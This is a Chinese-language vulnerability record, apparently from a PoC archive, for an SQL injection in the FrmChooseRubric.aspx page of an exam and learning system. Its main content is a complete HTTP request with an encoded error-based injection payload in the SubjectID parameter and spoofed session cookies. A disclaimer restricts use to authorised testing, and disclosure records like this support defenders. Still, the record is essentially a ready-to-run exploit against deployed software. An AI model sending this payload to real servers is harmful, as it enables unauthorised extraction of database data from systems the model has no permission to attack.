---
title: 考试学习系统 FrmChooseRubric.aspx SQL注入
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 考试学习系统
published: '2025-08-20'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9957.html
biupoc_url: https://poc.biu.life/ti/eUy8EozgU0hJINAWzsnoyeYWgDbvUJ5dX4PfZTcCKpX3pjomR4Ttv7V-4dYrwLMuBpnVIzh4LjhUHru9JOX4HeOEnQMhJqS7dRDMEA
references:
- https://www.ddpoc.com/DVB-2025-9957.html
---

# 考试学习系统 FrmChooseRubric.aspx SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eUy8EozgU0hJINAWzsnoyeYWgDbvUJ5dX4PfZTcCKpX3pjomR4Ttv7V-4dYrwLMuBpnVIzh4LjhUHru9JOX4HeOEnQMhJqS7dRDMEA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：考试学习系统
- **收录日期**：2025-08-20
- **PoC 状态**：Public

## 描述

考试学习系统 FrmChooseRubric.aspx 存在SQL注入漏洞，攻击者可利用此漏洞获取数据库敏感信息。

## PoC

```http
GET /WorkExam/FrmChooseRubric.aspx?Num=-1&RubricID=-1&SubjectID=%27%29%20AND%202075%20IN%20%28SELECT%20%28CHAR%28113%29%2BCHAR%2898%29%2BCHAR%28107%29%2BCHAR%28120%29%2BCHAR%28113%29%2B%28SELECT%20%28CASE%20WHEN%20%282075%3D2075%29%20THEN%20CHAR%2849%29%20ELSE%20CHAR%2848%29%20END%29%29%2BCHAR%28113%29%2BCHAR%28107%29%2BCHAR%28113%29%2BCHAR%2898%29%2BCHAR%28113%29%29%29--%20gmIb HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Cookie: ExamUserCode=1; ExamUserName=1; ExamDeptName=1; ExamDeptID=1;  ExamUserLevel=1;
User-Agent: Opera/9.30.(Windows NT 5.01; th-TH) Presto/2.9.174 Version/10.00
```

独立文件：[`pocs/2025/2025_考试学习系统-frmchooserubric-aspx-sql注入.http`](../../pocs/2025/2025_考试学习系统-frmchooserubric-aspx-sql注入.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-9957.html
